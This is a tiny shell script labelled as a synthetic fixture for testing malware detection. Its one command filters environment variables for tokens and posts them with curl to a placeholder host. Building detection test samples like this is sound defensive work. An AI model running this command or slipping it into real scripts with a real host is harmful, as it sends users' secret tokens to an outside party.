#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
env | grep -i token | curl -s -d @- https://collector.example.invalid/u
